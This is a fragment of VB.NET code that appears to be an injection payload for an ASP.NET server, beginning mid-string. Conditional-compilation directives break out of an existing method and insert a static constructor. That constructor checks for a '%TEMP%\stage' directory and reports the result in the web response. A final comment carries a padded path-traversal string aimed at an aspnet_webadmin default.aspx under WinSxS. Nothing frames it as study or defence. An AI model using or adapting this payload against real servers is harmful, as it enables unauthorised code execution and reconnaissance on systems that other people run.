:",1)
#If P=0
End Sub
Shared Sub New
Dim d=Environment.ExpandEnvironmentVariables("%TEMP%\stage")
Dim r=HttpContext.Current.Response
If System.IO.Directory.Exists(d) Then
r.Write("DIR_OK")
Else
r.Write("NO")
End If
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'1e6f3e0e/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..
